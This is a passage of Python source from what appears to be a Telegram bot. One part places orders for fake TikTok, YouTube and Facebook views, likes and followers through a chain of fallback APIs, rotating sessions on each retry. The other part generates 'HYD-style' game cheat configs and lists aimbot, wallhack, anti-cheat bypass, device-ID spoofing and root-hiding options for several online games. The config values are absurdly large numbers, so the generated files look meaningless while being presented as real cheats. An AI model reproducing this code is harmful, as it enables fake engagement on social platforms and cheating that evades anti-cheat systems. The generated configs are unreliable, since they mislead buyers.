            "TW_RETWEETS":        self.SVC["TW_RETWEETS"],
            "YT_VIEWS":           self.SVC["YT_VIEWS"],
            "YT_SUBSCRIBERS":     self.SVC["YT_SUBSCRIBERS"],
            "YT_LIKES":           self.SVC["YT_LIKES"],
            "YT_COMMENTS":        self.SVC["YT_COMMENTS"],
        }
        service_id = svc_map.get(key, 229)

        video_id = None
        username = None

        # ── Extract target info ───────────────────────────────────────────
        if platform_code.upper() == "TT" and "FOLLOWER" not in boost_type.upper():
            steps.append("🔍 Extracting TikTok video ID...")
            video_id = self._check_video_id(sess, target_url)
            if not video_id: video_id = self._extract_video_id(target_url)
            if not video_id:
                # Try treating URL as a plain video ID
                m = _re.search(r'(\d{15,25})', target_url)
                if m: video_id = m.group(1)
            if not video_id:
                return {"success":False,"order_id":"N/A",
                        "message":"⚠️ Could not find video ID. Make sure URL is a TikTok video URL.",
                        "steps":steps}
            steps.append(f"✅ Video ID: `{video_id}`")

        elif platform_code.upper() == "TT" and "FOLLOWER" in boost_type.upper():
            steps.append("👤 Extracting TikTok username...")
            username = self._extract_username(target_url)
            if not username:
                # Accept plain username as input
                clean = target_url.strip().lstrip("@").split("/")[-1]
                if _re.match(r'^[a-zA-Z0-9_.]{3,30}$', clean):
                    username = clean
            if not username:
                return {"success":False,"order_id":"N/A",
                        "message":"⚠️ Could not extract username. Try format: @username or full profile URL.",
                        "steps":steps}
            steps.append(f"✅ Username: `@{username}`")
            steps.append("🔗 Validating account...")
            valid = self._check_username_proxy(sess, username)
            steps.append("✅ Account valid" if valid else "⚠️ Proceeding anyway")

        else:
            steps.append(f"🔗 Target: `{target_url[:60]}...`" if len(target_url) > 60 else f"🔗 Target: `{target_url}`")

        steps.append(f"📦 Placing order on {len(self.FALLBACK_APIS)+1} APIs...")

        # ── Try primary API + all fallbacks ────────────────────────────────
        all_apis = [self.BASE_URL] + self.FALLBACK_APIS
        alt_ids  = self.SVC_ALT.get(key, [service_id])

        for api_idx, api_url in enumerate(all_apis):
            # Use primary service ID for first API, alternate IDs for fallbacks
            sid = service_id if api_idx == 0 else (alt_ids[api_idx] if api_idx < len(alt_ids) else service_id)
            for retry in range(3):  # 3 retries per API
                try:
                    sess = self._make_session()  # fresh IP per retry
                    extra = {}
                    if platform_code.upper() == "FB": extra["username"] = "share"
                    ok, order_id, raw = self._place_order(
                        sess, sid, target_url, api_url=api_url,
                        video_id=video_id, username=username, extra_data=extra)
                    if ok:
                        steps.append(f"✅ Order placed via API {api_idx+1}! ID: `{order_id}`")
                        return {
                            "success":  True,
                            "order_id": str(order_id),
                            "message":  "✅ Order placed successfully!",
                            "steps":    steps,
                            "api_used": api_url,
                            "raw":      raw,
                        }
                    else:
                        if retry == 2:  # last retry for this API
                            steps.append(f"⚠️ API {api_idx+1} failed: {order_id}")
                        time.sleep(0.5)
                except Exception as e:
                    if retry == 2:
                        steps.append(f"⚠️ API {api_idx+1} error: {e}")
                    time.sleep(0.5)

        # All APIs exhausted
        steps.append("❌ All APIs failed. Order could not be placed.")
        return {
            "success":  False,
            "order_id": "N/A",
            "message":  "❌ All boost APIs failed. Try again in a few minutes.",
            "steps":    steps,
            "raw":      {},
        }


# Global boost engine instance
_boost_engine = RealBoostEngine()


# =====================================================================
#   CONFIG GENERATOR V3 — HYD-STYLE PROFESSIONAL AIM CONFIGS
#   Based on real HYD x MYK aim assist parameter system
#   Intensities: 30 / 50 / 90 / 100 / BRUTAL (BRUTAL = all 60-100 range)
#   Games: CODM / MLBB / FREEFIRE / PUBG / BLOODSTRIKE / ROBLOX / VALORANT
#   Output: .xml / .json / .ini / .cfg / .lua / .py scripts per game
# =====================================================================

CONFIG_INTENSITIES = ["30", "50", "70", "90", "100", "BRUTAL"]

CONFIG_TYPES = {
    "CODM": [
        # ── AIM / LOCK ──
        "AIM_ASSIST_LOCK","FULL_AIMBOT_HEADSHOT","GYRO_AIMBOT","SMOOTH_TRACK_AIM",
        "BRUTAL_AIM_LOCK","AUTO_HEADSHOT","SNAP_AIM_V2","MAGNETIC_AIM","PREDICTION_AIM",
        "SILENT_AIM","BONE_AIM_HEAD","BONE_AIM_NECK","BONE_AIM_CHEST","BONE_AIM_PELVIS",
        "AIM_THROUGH_SMOKE","AIM_THROUGH_WALL","AIM_THROUGH_DOOR","AIM_IN_WATER",
        "AIM_IN_FOG","AIM_NIGHT_MODE","THERMAL_AIM","INFRARED_AIM","RADAR_AIM",
        "LOCK_ON_VEHICLE","LOCK_ON_CHOPPER","LOCK_ON_TURRET","LOCK_ALL_ENEMIES",
        "360_AIM_ROTATE","BULLET_CURVE_AIM","INSTANT_LOCK","FORCE_HEADSHOT",
        "SNAP_NECK_AIM","AIM_ASSIST_MP","AIM_ASSIST_BR","AIM_ASSIST_RANKED",
        "CROSSHAIR_LOCK","SMART_AIM","ADAPTIVE_AIM","DYNAMIC_AIM_ASSIST",
        "SCOPE_AIM_BOOST","HIPFIRE_AIM_LOCK","FAST_DRAG_CROSSHAIR",
        "ULTRA_FAST_DRAG","DRAG_CROSSHAIR_ASSIST","CROSSHAIR_SNAP_HEAD",
        # ── NO RECOIL / WEAPON ──
        "NO_RECOIL","RAPID_FIRE","BULLET_SPREAD_ZERO","MAX_DAMAGE","INFINITE_AMMO",
        "BULLET_PENETRATION","ONE_SHOT_KILL","WEAPON_SPEED_UP","NO_SWAY","FULL_AUTO",
        "BURST_FIRE_BOOST","INFINITE_RELOAD","INSTANT_RELOAD","NO_GUN_BOB",
        "WEAPON_DAMAGE_X10","WEAPON_DAMAGE_X100","ARMOR_PIERCE_MAX","BULLET_VELOCITY_MAX",
        "MAGAZINE_INFINITE","AMMO_REGEN","GUN_SKIN_UNLOCK","WEAPON_BLUEPRINT_ALL",
        "ATTACHMENTS_UNLOCK","CAMO_UNLOCK_ALL","MAX_WEAPON_LEVEL","OPERATOR_UNLOCK",
        "NO_SPREAD_HIPFIRE","REDUCED_FLINCH","ZERO_FLINCH","RECOIL_PATTERN_FLAT",
        "WEAPON_SWAP_INSTANT","FAST_MELEE","ONE_HIT_MELEE","KNIFE_TELEPORT",
        "LAUNCHER_SPEED","SNIPER_NO_SWAY","SNIPER_HOLD_BREATH","SHOTGUN_RANGE_MAX",
        "SMG_FIRE_RATE_MAX","AR_DAMAGE_MAX","LMG_NO_OVERHEAT","MARKSMAN_AUTO",
        # ── MOVEMENT / SPEED ──
        "SPEED_BOOST","SPEED_ULTRA","TELEPORT_HACK","BUNNY_HOP","JUMP_BOOST",
        "SLIDE_CANCEL_FAST","INFINITE_SLIDE","HANG_GLIDER_SPEED","SWIM_SPEED",
        "VAULT_INSTANT","NO_FALL_DAMAGE","DOUBLE_JUMP","TRIPLE_JUMP","FLY_HACK",
        "WALL_RUN","CROUCH_SPEED","PRONE_SPEED","PARACHUTE_SPEED","ZIPLINE_SPEED",
        "LADDER_SPEED","DOOR_OPEN_INSTANT","ANIMATION_CANCEL","STEP_SOUND_OFF",
        "FOOTPRINT_REMOVE","NO_SWAY_WALK","MOVEMENT_PREDICT","GHOST_WALK",
        # ── ESP / VISUAL ──
        "WALLHACK_ESP","FOV_MAX","RADAR_HACK","ENEMY_GLOW","ESP_FULL",
        "ESP_BOX_3D","ESP_SKELETON","ESP_HEALTH_BAR","ESP_DISTANCE","ESP_NAME",
        "ESP_WEAPON","ESP_VEHICLE","LOOT_ESP","CRATE_ESP","AIRDROP_ESP",
        "REDZONE_WARN","ZONE_TIMER_ESP","SUPPLY_CRATE_GLOW","MINIMAP_FULL",
        "NIGHT_VISION","ZOOM_FOV_MAX","REMOVE_GRASS","REMOVE_SMOKE","REMOVE_FOG",
        "REMOVE_WEATHER","XRAY_VISION","SPECTATOR_DETECT","REPLAY_UNLOCK",
        "NAME_SHOW_ALL","PING_SHOW_ALL","RANK_BYPASS","SCORE_ESP",
        # ── PROTECTION / ANTI-BAN ──
        "ANTI_BAN_V3","ANTI_CHEAT_BYPASS","SIGNATURE_BYPASS","MEMORY_PROTECT",
        "ANTI_SCREENSHOT","ANTI_DEBUG","ANTI_HOOK","ANTI_INJECT","ANTI_DUMP",
        "SPOOF_DEVICE_ID","SPOOF_IMEI","SPOOF_MAC","SPOOF_IP","SPOOF_HWID",
        "PROCESS_HIDE","THREAD_HIDE","ANTI_EMULATOR_DETECT","ROOT_HIDE",
        "SSL_BYPASS","CERT_BYPASS","INTEGRITY_BYPASS","CRASH_PREVENT",
        "LOG_CLEANER","TRACE_REMOVE","HOOK_BYPASS_V2","KERNEL_BYPASS",
        "VM_PROTECT_BYPASS","FRIDA_BYPASS","XPOSED_HIDE","MAGISK_HIDE",
        # ── GAME MODES / BR ──
        "BR_FULL_LOOT","BR_SAFE_ZONE_MAX","BR_KILL_FEED","BR_TEAM_PING",
        "BR_REVIVE_INSTANT","BR_HEALTH_MAX","BR_ARMOR_MAX","BR_AMMO_MAX",
        "BR_VEHICLE_SPAWN","BR_AIRDROP_FAST","BR_CIRCLE_STOP","BR_POSITION_LOCK",
        "BR_ENEMY_TRACK","BR_SQUAD_HACK","BR_SOLO_WINS","BR_LEGENDARY_FINISH",
        # ── GAME MODES / MP ──
        "MP_SCORE_BOOST","MP_KILL_CONFIRM","MP_HARDPOINT_CAP","MP_DOM_SCORE",
        "MP_TDM_WIN","MP_FFA_WIN","MP_SEARCH_WIN","MP_SPAWN_PROTECT",
        "MP_RESPAWN_FAST","MP_STREAK_UNLOCK","MP_SCORESTREAK_MAX","MP_OPERATOR_KILL",
        "MP_CHALLENGE_AUTO","MP_DAILY_COMPLETE","MP_SEASONAL_MAX","MP_COD_POINTS",
        # ── RANKED / COMPETITIVE ──
        "RANKED_CARRY","RANKED_PROTECTION","RANKED_SCORE_BOOST","RANKED_WIN_STREAK",
        "RANKED_LOSS_BLOCK","RANKED_DIVISION_MAX","LEGENDARY_RANK","MYTHIC_RANK",
        "TOURNAMENT_AIM","TOURNAMENT_PROTECT","ESPORTS_MODE","PRO_AIM_CONFIG",
        # ── VISUAL MODS ──
        "SKIN_CHANGER","CAMO_ALL_UNLOCK","CALLING_CARD_ALL","EMBLEM_ALL",
        "WEAPON_CHARM_ALL","STICKER_ALL","SPRAY_ALL","GESTURE_ALL",
        "OPERATOR_SKIN_ALL","BATTLE_PASS_MAX","SEASON_UNLOCK","CP_SPOOF",
        # ── COMBOS ──
        "ALL_IN_ONE_PRO","ALL_IN_ONE_BRUTAL","RANKED_RANKED_MODE","TOURNAMENT_MODE",
        "BR_COMBO","MP_COMBO","STEALTH_COMBO","MAX_COMBO","GODMODE_COMBO",
        "SMOOTH_AIM_COMBO","FAST_DRAG_COMBO","INVISIBLE_COMBO","SUPER_COMBO",
        "ULTRA_COMBO","MEGA_COMBO","BEAST_MODE","SUPREME_MODE","GOD_MODE",
        "OVERPOWERED_MODE","AIMBOT_PLUS_ESP","FULL_HACK_SUITE","COMPLETE_PACK",
    ],
    "MLBB": [
        "AIM_LOCK","ATTACK_SPEED_MAX","COOLDOWN_ZERO","DAMAGE_BOOST","MAP_HACK",
        "AUTO_SKILL_COMBO","SPEED_BOOST","HP_MAX","MANA_INFINITE","ANTI_BAN",
        "SKILL_RANGE_BOOST","JUNGLE_TIMER","ALL_IN_ONE","AUTO_FARM","PUSH_BOT",
        "LORD_HACK","TURTLE_HACK","GOLD_HACK","EXP_HACK","EMBLEM_MAX",
        "HERO_UNLOCK","SKIN_UNLOCK","BATTLE_SPELL_BOOST","ITEM_HACK",
        "RESPAWN_FAST","INVISIBLE_MODE","BLINK_HACK","TOWER_BYPASS",
        "RECALL_INSTANT","TELEPORT_HACK","ENEMY_ESP","BUSH_REVEAL",
        "WARD_ESP","DRONE_VIEW","MINIMAP_HACK","ANTI_CC","INVINCIBLE",
        "COMBO_ASSIST","ULTIMATE_ALWAYS_READY","PASSIVE_TRIGGER","ALL_HEROES",
    ],
    "FREEFIRE": [
        "AIM_ASSIST","AUTO_HEADSHOT","SENSITIVITY_MAX","NO_RECOIL","RAPID_FIRE",
        "SPEED_MAX","DAMAGE_BOOST","WALLHACK","ANTI_BAN","ESP_ENEMIES",
        "LOOT_ESP","VEHICLE_SPEED","ALL_IN_ONE","AMMO_INFINITE","HEALTH_MAX",
        "GLOO_WALL_HACK","PARACHUTE_SPEED","AIM_THROUGH_SMOKE","AIM_THROUGH_WALL",
        "SCOPE_ZOOM_MAX","SILENT_AIM","SAFE_ZONE_ESP","RANK_BOOST","DIAMOND_HACK",
        "GOLD_HACK","GUN_SKIN_ALL","CHARACTER_UNLOCK","PET_HACK","COSTUME_ALL",
        "BOOYAH_ASSIST","KILL_ESP","DAMAGE_ESP","VOICE_DETECT","ENEMY_COUNT",
        "ZONE_PREDICT","AIRDROP_ESP","FAST_REVIVE","REVIVE_ANYWHERE","CROUCH_AIM",
    ],
    "PUBG": [
        "AIM_ASSIST","NO_RECOIL","SENSITIVITY_PRO","ANTI_BAN","SPEED_BOOST",
        "DAMAGE_BOOST","WALLHACK","VEHICLE_HACK","LOOT_ESP","ALL_IN_ONE",
        "SILENT_AIM","AMMO_INFINITE","HEALTH_MAX","ZONE_ESP","AIRDROP_ESP",
        "SCOPE_HACK","GRENADE_HACK","KILL_HIGHLIGHT","BLUE_ZONE_STOP",
        "FLARE_HACK","COMPANION_BOOST","RANK_PROTECT","UC_HACK","CRATE_ESP",
        "DACIA_SPEED","BUGGY_FLY","FLOAT_GLITCH","PARACHUTE_CONTROL",
        "PRONE_SPEED","QUICK_PEEK","LEAN_SPEED","COVER_AIM","GYROSCOPE_LOCK",
        "THROWABLE_RANGE","MEDKIT_INSTANT","BANDAGE_INSTANT","PAINKILLERS_MAX",
    ],
    "BLOODSTRIKE": [
        "AIM_ASSIST","AUTO_HEADSHOT","NO_RECOIL","SPEED_MAX","ANTI_BAN",
        "ALL_IN_ONE","WALLHACK","AMMO_INFINITE","DAMAGE_MAX","ESP_ENEMIES",
        "LOOT_ESP","VEHICLE_SPEED","HEALTH_MAX","ZONE_ESP","SILENT_AIM",
        "SCOPE_ZOOM","FAST_REVIVE","CRATE_ESP","KILL_ESP","RANK_BOOST",
    ],
    "ROBLOX": [
        "SPEED_BOOST","FLY_HACK","NOCLIP","INF_JUMP","ESP_ENEMIES","AIMBOT",
        "INFINITE_YIELD","ANTI_BAN","ALL_IN_ONE","ROBUX_HACK","ADMIN_CMD",
        "GOD_MODE","ESP_FULL","ANTI_CHEAT","KILL_ALL","TELEPORT",
        "ITEM_ESP","CHEST_ESP","SPEED_MAX","JUMP_MAX","WALL_BYPASS",
        "SAFE_CHAT_BYPASS","CHAT_FLOOD","GAME_HACK","SERVER_SIDE_HACK",
    ],
}

# ─── Value helpers ────────────────────────────────────────────────────────────
# BRUTAL = 60–100 range (per user spec)
# 100    = high but slightly below brutal max
# 90     = strong
# 70     = mid-high
# 50     = mid
# 30     = light

def _v(intensity: str, v30, v50, v90, v100, vbrutal):
    """Return int value by intensity."""
    i = str(intensity).upper()
    if i == "70":
        # Interpolate midpoint between 50 and 90
        return int((v50 + v90) / 2)
    m = {"30":v30,"50":v50,"90":v90,"100":v100,"BRUTAL":vbrutal}
    return m.get(i, v50)

def _vf(intensity: str, v30, v50, v90, v100, vbrutal):
    """Return float value by intensity."""
    i = str(intensity).upper()
    if i == "70":
        # Interpolate midpoint between 50 and 90
        raw = (v50 + v90) / 2
        return round(raw, 4) if abs(raw) < 1 else round(raw, 3)
    m = {"30":v30,"50":v50,"90":v90,"100":v100,"BRUTAL":vbrutal}
    return m.get(i, v50)

# ─── Ultra-scale value constants (based on HYD reference × 1000) ─────────────
# Reference values from HYD source: aimStrength=391T, supremeDominance=9.2Q
# BRUTAL = reference × 1000 = absolute maximum
# Each lower intensity is a fraction of BRUTAL

# CODM BRUTAL reference (× 1000 from HYD sample)
_C = {
    "aimStrength":         3.912090105607830e17,
    "lockStrength":        8.983211559298735e17,
    "hardLockAngle":       4.096219511512090e17,
    "cameraStickiness":    2.599042214500652e17,
    "magnetismForce":      4.824578433173998e17,
    "targetSnap":          4.685461999163020e17,
    "trackingStrength":    5.288395720690205e17,
    "trackingResponsive":  3.362315160739769e17,
    "movementPrediction":  3.791392414171578e17,
    "autoCorrectionSpeed": 9.684662258734074e17,
    "dragAssist":          4.962242125799149e17,
    "recoilComp":          1.776779549350952e17,
    "horizontalRecoil":    5.220825588984754e17,
    "verticalRecoil":      4.404693080026007e17,
    "headshotBias":        9.825675874112752e17,
    "extraPrecision":      9.528755738751150e17,
    "fireRateEnhance":     1.914616178836009e17,
    "aimSnapBoost":        1.074488116119840e18,
    "bulletMagnetRadius":  5.512317307225372e17,
    "autoAimSpeed":        6.483805418566435e17,
    "lockOnSpeed":         2.674421420437593e17,
    "targetSwitchSpeed":   6.207585469961981e17,
    "adsSpeed":            9.460394971799549e17,
    "hipfireAccuracy":     1.026117578489846e18,
    "sprayControl":        7.589607018237985e17,
    "hitboxMultiplier":    7.173328095193914e17,
    "enemyDetectRange":    1.030511171104077e18,
    "aimAssistRadius":     4.806155504859894e17,
    "stickyAimForce":      4.458587602517167e17,
    "lockOnDuration":      4.020027516476073e17,
    "godModePower":        7.380679426222352e18,
    "supremeDominance":    9.265483972452216e18,
    "ultimatePower":       9.577040037936800e18,
}

def _hyd_params(intensity: str, game: str = "CODM") -> dict:
    """
    Returns full HYD-style aim assist parameter dict scaled to intensity.
    CODM BRUTAL = ultra-scale (× 1000 stronger than HYD reference values).
    Other games scale proportionally.
    Lower intensities are fractional:
      30%=0.001×, 50%=0.01×, 90%=0.3×, 100%=0.5×, BRUTAL=1.0×
    """
    i = str(intensity).upper()
    g = str(game).upper()

    # Game-specific scale multiplier
    game_scale = {
        "CODM": 1.0, "FREEFIRE": 0.8, "PUBG": 0.7,
        "MLBB": 0.6, "BLOODSTRIKE": 0.9, "ROBLOX": 0.5,
    }.get(g, 0.7)

    # Intensity fraction against BRUTAL
    int_frac = {"30": 0.001, "50": 0.01, "70": 0.05, "90": 0.3,
                "100": 0.5, "BRUTAL": 1.0}.get(i, 0.01)

    def _s(base_val):
        """Scale a base value by intensity × game_scale."""
        return round(base_val * int_frac * game_scale, 2)

    def _si(base_val):
        return max(1, int(base_val * int_frac * game_scale))

    def _inv(base_val):
        """For 'lower = better' values (delays, recovery times), invert scale."""
        raw = base_val * (1.0 - int_frac * game_scale * 0.9)
        return round(max(0.0001, raw), 6)

    return {
        # ── Core aim (ultra-scale) ──
        "base_strength":                _s(_C["aimStrength"]),
        "lock_strength":                _s(_C["lockStrength"]),
        "soft_lock_angle":              _s(80.0),   # angle caps naturally
        "hard_lock_angle":              _s(65.0),
        "auto_track_speed":             _s(_C["trackingStrength"]),
        "target_magnetism":             _s(_C["magnetismForce"]),
        "rotation_magnetism":           _s(_C["aimSnapBoost"] * 0.9),
        "frontal_cone_size":            min(360.0, _s(360.0)),
        "tracking_responsiveness":      _s(_C["trackingResponsive"]),
        # ── ADS / hipfire ──
        "ads_tracking_multiplier":      _s(_C["adsSpeed"]),
        "hipfire_tracking_multiplier":  _s(_C["hipfireAccuracy"]),
        "ads_transition_speed":         _inv(0.15),
        "hipfire_spread_reduction":     min(1.0, _s(1.0)),
        # ── Snap lock ──
        "snap_lock_speed":              _inv(0.05),
        "snap_lock_range":              _s(_C["aimAssistRadius"]),
        "snap_recovery_delay":          _inv(0.1),
        "snap_precision":               min(1.0, _s(1.0)),
        "snap_target_priority":         _s(_C["targetSnap"]),
        # ── Friction / slowdown ──
        "friction_strength":            min(1.0, _s(1.0)),
        "friction_zone_radius":         _s(_C["bulletMagnetRadius"]),
        "aim_slowdown_strength":        min(1.0, _s(1.0)),
        "aim_slowdown_radius":          _s(_C["aimAssistRadius"] * 0.5),
        "dynamic_friction":             _s(_C["dragAssist"]),
        # ── Recoil correction ──
        "vertical_correction_strength": _s(_C["recoilComp"]),
        "horizontal_correction_strength": _s(_C["recoilComp"]),
        "recoil_compensation_strength": _s(_C["recoilComp"]),
        "vertical_recoil_pattern":      _inv(0.8),
        "horizontal_recoil_pattern":    _inv(0.6),
        # ── Target priority ──
        "target_priority_weight":       _s(_C["headshotBias"]),
        "distance_falloff_curve":       _inv(0.3),
        "max_lock_distance":            _s(_C["enemyDetectRange"]),
        "min_lock_distance":            _inv(5.0),
        "head_priority_multiplier":     _s(_C["headshotBias"]),
        "center_mass_priority":         _s(_C["headshotBias"] * 0.7),
        # ── Motion prediction ──
        "motion_prediction_strength":   _s(_C["movementPrediction"]),
        "target_direction_prediction":  _s(_C["movementPrediction"]),
        "velocity_estimation":          _s(_C["autoCorrectionSpeed"]),
        "acceleration_compensation":    _s(_C["autoCorrectionSpeed"]),
        "lead_target_amount":           _s(_C["movementPrediction"] * 0.5),
        # ── Smoothing ──
        "smoothing_curve":              _inv(0.1),
        "aim_entry_smoothness":         _inv(0.05),
        "aim_exit_smoothness":          _inv(0.08),
        "transition_blend_time":        _inv(0.12),
        "curve_interpolation":          min(1.0, _s(1.0)),
        # ── Reticle ──
        "reticle_drag_speed":           _s(_C["dragAssist"]),
        "reticle_drag_limit":           min(100.0, _s(100.0)),
        "reticle_stickiness_radius":    _s(_C["stickyAimForce"]),
        "reticle_snap_back_speed":      _inv(0.15),
        # ── Magnet ──
        "magnet_persistence_time":      _s(_C["lockOnDuration"]),
        "lock_break_threshold":         _inv(0.02),
        "magnet_strength_decay":        _inv(0.15),
        "magnet_reacquisition_time":    _inv(0.5),
        # ── Multi-target ──
        "multi_target_switch_speed":    _inv(0.15),
        "multi_target_priority_curve":  _s(_C["targetSwitchSpeed"]),
        "target_switch_delay":          _inv(0.08),
        "simultaneous_target_limit":    _si(50),
        # ── Advanced ──
        "crosshair_gravity":            _s(_C["cameraStickiness"]),
        "ads_tightness_factor":         _s(_C["adsSpeed"]),
        "quick_peek_assist":            _s(_C["autoAimSpeed"]),
        "movement_assist_blend":        _s(_C["dragAssist"]),
        "burst_entry_snap":             _s(_C["aimSnapBoost"]),
        "aim_reacquire_speed":          _inv(0.1),
        # ── Environmental ──
        "environment_noise_penalty":    _inv(0.1),
        "camouflage_penalty":           _inv(0.05),
        "weather_effect_multiplier":    min(1.0, _s(1.0)),
        "lighting_adjustment":          _s(1.5),
        # ── Stability ──
        "lock_stability_over_time":     _s(_C["lockOnDuration"]),
        "adaptive_track_adjustment":    _s(_C["trackingStrength"]),
        "target_heat_signature_lock":   _s(_C["godModePower"] * 0.01),
        "weak_spot_bias":               _s(_C["headshotBias"]),
        "engagement_learning_rate":     _inv(0.15),
        # ── Distance ──
        "close_range_multiplier":       _s(_C["supremeDominance"] * 0.5),
        "mid_range_multiplier":         _s(_C["supremeDominance"] * 0.4),
        "long_range_multiplier":        _s(_C["supremeDominance"] * 0.3),
        "extreme_range_multiplier":     _s(_C["supremeDominance"] * 0.2),
        # ── Weapon multipliers ──
        "rifle_mode_multiplier":        _s(_C["fireRateEnhance"]),
        "sniper_mode_multiplier":       _s(_C["extraPrecision"]),
        "smg_mode_multiplier":          _s(_C["fireRateEnhance"] * 1.2),
        "shotgun_mode_multiplier":      _s(_C["fireRateEnhance"] * 1.5),
        "pistol_mode_multiplier":       _s(_C["fireRateEnhance"] * 0.9),
        # ── Fine tuning ──
        "micro_adjustment_sensitivity": min(1.0, _s(1.0)),
        "input_lag_compensation":       _inv(0.05),
        "frame_rate_stabilization":     _s(_C["supremeDominance"] * 0.1),
        "precision_mode":               min(1.0, _s(1.0)),
        "aggressive_mode":              _s(_C["ultimatePower"]),
        # ── Rotation ──
        "rotation_speed":               _s(_C["autoCorrectionSpeed"] * 0.001),
        "rotation_acceleration":        _s(_C["autoCorrectionSpeed"] * 0.0005),
        "rotation_damping":             min(1.0, _s(1.0)),
        # ── Extra HYD params ──
        "godmode_power":                _s(_C["godModePower"]),
        "supreme_dominance":            _s(_C["supremeDominance"]),
        "ultimate_power":               _s(_C["ultimatePower"]),
        "aim_snap_boost":               _s(_C["aimSnapBoost"]),
        "bullet_magnetism":             _s(_C["bulletMagnetRadius"]),
        "lock_on_speed":                _s(_C["lockOnSpeed"]),
        "hitbox_multiplier":            _s(_C["hitboxMultiplier"]),
        "spray_control":                _s(_C["sprayControl"]),
        "extra_precision":              _s(_C["extraPrecision"]),
        "through_smoke_aim":            1 if i == "BRUTAL" else int(int_frac >= 0.3),
        "through_wall_aim":             1 if i == "BRUTAL" else int(int_frac >= 0.5),
        "through_door_aim":             1 if i == "BRUTAL" else int(int_frac >= 0.3),
        "auto_fire_on_lock":            1 if i == "BRUTAL" else 0,
        "silent_aim_mode":              1 if i == "BRUTAL" else 0,
        "wall_aim_enabled":             1 if i == "BRUTAL" else int(int_frac >= 0.5),
        "smoke_penetration":            1 if i in ("BRUTAL","100") else 0,
        "magnetic_pull_force":          _s(_C["magnetismForce"]),
    }

def generate_config(game: str, config_type: str, intensity: str) -> str:
    """Generate professional HYD-style game config file with real scripts."""
    import json as _json
    game        = game.upper()
    config_type = config_type.upper().replace(" ", "_")
    intensity   = str(intensity).upper()
    is_brutal   = intensity == "BRUTAL"
    now         = __import__('datetime').datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    SEP         = "=" * 72
    SEP2        = "-" * 72

    p = _hyd_params(intensity, game)  # full parameter dict — game-scaled ultra values

    # ── Shared header ──────────────────────────────────────────────────────
    def header(title):
        return (
            f"{SEP}\n"
            f"  SENJU VIP x HYD CONFIG GENERATOR\n"
            f"  Game       : {game}\n"
            f"  Config     : {title}\n"
            f"  Intensity  : {intensity}{'  ← BRUTAL MODE (60-100 range)' if is_brutal else ''}\n"
            f"  Generated  : {now}\n"
            f"  @SenJUModz  |  t.me/SenjuChannel\n"
            f"{SEP}\n\n"
        )

    # ── Shared XML block builder ───────────────────────────────────────────
    def xml_block(extra_attrs=""):
        return (
            f'<?xml version="1.0" encoding="UTF-8"?>\n'
            f'<SenjuConfig version="5.0" game="{game}" intensity="{intensity}" author="SENJU x HYD">\n'
            f'  <AimAssist enabled="true"\n'
            f'    baseStrength="{p["base_strength"]}"\n'
            f'    lockStrength="{p["lock_strength"]}"\n'
            f'    softLockAngle="{p["soft_lock_angle"]}"\n'
            f'    hardLockAngle="{p["hard_lock_angle"]}"\n'
            f'    autoTrackSpeed="{p["auto_track_speed"]}"\n'
            f'    targetMagnetism="{p["target_magnetism"]}"\n'
            f'    rotationMagnetism="{p["rotation_magnetism"]}"\n'
            f'    frontalConeSize="{p["frontal_cone_size"]}"\n'
            f'    trackingResponsiveness="{p["tracking_responsiveness"]}"/>\n'
            f'  <AimingModes\n'
            f'    adsTrackingMultiplier="{p["ads_tracking_multiplier"]}"\n'
            f'    hipfireTrackingMultiplier="{p["hipfire_tracking_multiplier"]}"\n'
            f'    adsTransitionSpeed="{p["ads_transition_speed"]}"\n'
            f'    hipfireSpreadReduction="{p["hipfire_spread_reduction"]}"/>\n'
            f'  <SnapLock snapSpeed="{p["snap_lock_speed"]}" snapRange="{p["snap_lock_range"]}"\n'
            f'    recoveryDelay="{p["snap_recovery_delay"]}" precision="{p["snap_precision"]}"\n'
            f'    targetPriority="{p["snap_target_priority"]}"/>\n'
            f'  <Friction strength="{p["friction_strength"]}" zoneRadius="{p["friction_zone_radius"]}"\n'
            f'    slowdownStrength="{p["aim_slowdown_strength"]}" slowdownRadius="{p["aim_slowdown_radius"]}"\n'
            f'    dynamicFriction="{p["dynamic_friction"]}"/>\n'
            f'  <Correction verticalStrength="{p["vertical_correction_strength"]}"\n'
            f'    horizontalStrength="{p["horizontal_correction_strength"]}"\n'
            f'    recoilCompensation="{p["recoil_compensation_strength"]}"\n'
            f'    verticalPattern="{p["vertical_recoil_pattern"]}"\n'
            f'    horizontalPattern="{p["horizontal_recoil_pattern"]}"/>\n'
            f'  <TargetPriority weight="{p["target_priority_weight"]}"\n'
            f'    falloffCurve="{p["distance_falloff_curve"]}"\n'
            f'    maxDistance="{p["max_lock_distance"]}" minDistance="{p["min_lock_distance"]}"\n'
            f'    headMultiplier="{p["head_priority_multiplier"]}"\n'
            f'    centerMass="{p["center_mass_priority"]}"/>\n'
            f'  <MotionPrediction strength="{p["motion_prediction_strength"]}"\n'
            f'    directionPrediction="{p["target_direction_prediction"]}"\n'
            f'    velocityEstimation="{p["velocity_estimation"]}"\n'
            f'    accelerationComp="{p["acceleration_compensation"]}"\n'
            f'    leadAmount="{p["lead_target_amount"]}"/>\n'
            f'  <Smoothing curve="{p["smoothing_curve"]}"\n'
            f'    entrySmoothness="{p["aim_entry_smoothness"]}"\n'
            f'    exitSmoothness="{p["aim_exit_smoothness"]}"\n'
            f'    blendTime="{p["transition_blend_time"]}"\n'
            f'    interpolation="{p["curve_interpolation"]}"/>\n'
            f'  <Reticle dragSpeed="{p["reticle_drag_speed"]}" dragLimit="{p["reticle_drag_limit"]}"\n'
            f'    stickinessRadius="{p["reticle_stickiness_radius"]}"\n'
            f'    snapBackSpeed="{p["reticle_snap_back_speed"]}"/>\n'
            f'  <Magnet persistenceTime="{p["magnet_persistence_time"]}"\n'
            f'    breakThreshold="{p["lock_break_threshold"]}"\n'
            f'    strengthDecay="{p["magnet_strength_decay"]}"\n'
            f'    reacquisitionTime="{p["magnet_reacquisition_time"]}"/>\n'
            f'  <MultiTarget switchSpeed="{p["multi_target_switch_speed"]}"\n'
            f'    priorityCurve="{p["multi_target_priority_curve"]}"\n'
            f'    switchDelay="{p["target_switch_delay"]}"\n'
            f'    simultaneousLimit="{p["simultaneous_target_limit"]}"/>\n'
            f'  <Advanced crosshairGravity="{p["crosshair_gravity"]}"\n'
            f'    adsTightness="{p["ads_tightness_factor"]}"\n'
            f'    quickPeek="{p["quick_peek_assist"]}"\n'
            f'    movementBlend="{p["movement_assist_blend"]}"\n'
            f'    burstSnap="{p["burst_entry_snap"]}"\n'
            f'    reacquireSpeed="{p["aim_reacquire_speed"]}"/>\n'
